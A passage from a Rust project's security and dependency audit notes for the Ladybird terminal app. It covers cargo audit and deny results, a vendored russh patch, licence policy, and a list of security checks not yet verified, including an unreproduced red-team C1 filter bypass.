- (v0.8) No new crates. `lb-remote` now names `pkcs8`, `aes`, `cbc`, `des` and `md5` itself, for key files.
- (v0.5) `russh` 0.66 (with `ssh-key` 0.7, `rsa` 0.10, RustCrypto ciphers/curves) for the native
  SSH client: `default-features = false`, `ring` backend, AES-GCM/CTR, ChaCha20-Poly1305,
  curve25519 and NIST ECDH, Ed25519/ECDSA/RSA keys, encrypted key files. No `aws-lc-rs`, no
  SHA-1 MACs, no DH group kex, no zlib. About 85 new crates in the lockfile, all MIT/Apache-2.0
  (or dual).
- (v0.7) `russh` 0.66.2 is vendored in `vendor/russh` with one client change: receive windows are
  returned when a channel's reader takes the data, so a slow or full-duplex channel cannot stall
  or deadlock the session, and what a channel may queue is bounded by its window.
  `vendor/russh/LADYBIRD.md` has the reason and the update steps, `ladybird.patch` the exact diff
  against the published crate. `cargo audit` and `cargo deny` do not match advisories to a path
  dependency, so it is checked by hand at each release. For v0.7.0, with the advisory database of
  2026-12-22: 0.66.2 is not affected, all seven `russh` advisories are fixed in 0.65.0 or earlier.
- `cargo audit` (advisory DB of 2026-12, re-run for v0.3.0): **0 vulnerabilities** after one fix.
  - **Fixed in v0.3.0:** RUSTSEC-2026-0459 (CVE-2026-119375). The bundled SQLite before 3.54.0
    could return uninitialised page-cache memory for a crafted database plus `-wal` pair. It
    came in with the history store (`rusqlite` 0.38 → `libsqlite3-sys` 0.36). Ladybird only
    opens its own `history.db` in the 0700 home, so it was not reachable in this threat model,
    but `rusqlite` is now 0.41 (`libsqlite3-sys` 0.39.1, SQLite 3.54.1).
  - Warnings, all for unmaintained crates with no fixed release:
    - RUSTSEC-2026-0192, `ttf-parser` 0.25. It comes in through `fontdb` in the GUI and only
      parses local system fonts, never pane or network data. It is ignored with that reason
      in `deny.toml`. Revisit when `fontdb` moves on.
    - RUSTSEC-2026-0370/0371/0372, `zvariant`, `zvariant_derive` and `zbus_names` 5.x. They
      are the Linux D-Bus side of the AccessKit accessibility tree and are not in the macOS
      build.
- `cargo deny check` (`deny.toml`): advisories, bans, licences and sources are all **ok**.
  - Licences allowed: MIT, Apache-2.0, BSD-2/3-Clause, ISC, Zlib, Unicode-3.0, BSL-1.0 and
    (new in v0.3.0, for `notify`) CC0-1.0, a public-domain dedication with no conditions.
    `r-efi`'s LGPL is only an `OR` alternative to MIT/Apache.
  - There is no copyleft obligation, so everything is compatible with distributing the binary.
  - Workspace crates are not published (`publish = false`) and are under MITNC-1.0 (`LICENSE`).
- Licence notices shipped with the programs (since 0.7.1): `LICENSE` and `THIRD-PARTY-NOTICES.txt` are in
  the app's `Resources` and in `share/doc/ladybird` of the Linux tarballs.
  - `scripts/gen-notices.py` writes the list from the crates linked on macOS, Linux and in the web
    client, with their licence texts. The packaging scripts run it with `--check` and stop when the file
    is out of date, so run it after every dependency change.
  - It covers the vendored **vte** fork (`crates/lb-term/src/vt/`) and **russh**
    (`vendor/russh/LADYBIRD.md` describes our change).
- Updates: **`tungstenite` is unified on 0.29 (v0.3.0).** Server, CLI and lb-remote moved from
  0.28. The GUI was already on 0.29 and now uses `default-features = false, features =
  ["handshake"]` like the others. `Cargo.lock` has one `tungstenite` and one
  `tokio-tungstenite`. No code changes were needed. The other major bumps available are not
  security fixes (`base64` 0.23, `fontdb` 0.24).

## Not verified
- Red team v0.4.0: the UTF-8 C1 bypass was confirmed against the filter's output only, not in a real
  xterm or GNOME Terminal. Which outer terminals honour C1 inside strings
  is from their documented behaviour. The web client was checked from its source and by HTTP
  requests to a loopback server (CSP and headers, asset paths, rebound `Host`, same-origin,
  cross-origin and `null` origins on `/ws`); no browser was opened.
- The cross-uid socket refusal on macOS (it needs a second local user). On Linux it was checked in a
  container in v0.7: with the directory and socket opened up on purpose, another uid was refused.
- Share tokens from a real non-loopback peer: `share_token_over_wss` (lb-cli tests) uses a
  `--tls` server on loopback, with the fingerprint pinned, plus `ws://` on loopback. A peer on
  the LAN is refused in plain text by the existing `may_auth` rule, which is not re-tested here.
- GUI link and open behaviour runs no `open` in tests; the argv construction is unit-tested
  instead, not a click in a real window.
